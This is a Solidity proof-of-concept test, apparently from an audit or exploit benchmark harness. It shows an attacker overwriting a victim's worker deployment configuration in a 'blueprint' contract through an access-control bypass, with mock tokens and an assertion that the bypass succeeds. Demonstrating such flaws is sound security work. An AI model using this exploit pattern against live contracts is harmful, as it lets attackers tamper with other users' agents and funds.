// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L11_r3 is ExhibitHarness {
    function _setupVictim(address victim, bytes32 pid) internal returns (bytes32 requestID) {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0xBEEF),
            "server",
            address(mockToken)
        );
    }

    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        bytes32 pid = keccak256("victim-project");
        bytes32 reqID = _setupVictim(victim, pid);

        bytes memory data = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken),
            pid,
            reqID,
            "attacker-config"
        );
        bool ok = _bypass("workerUpdatesForeignConfig", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
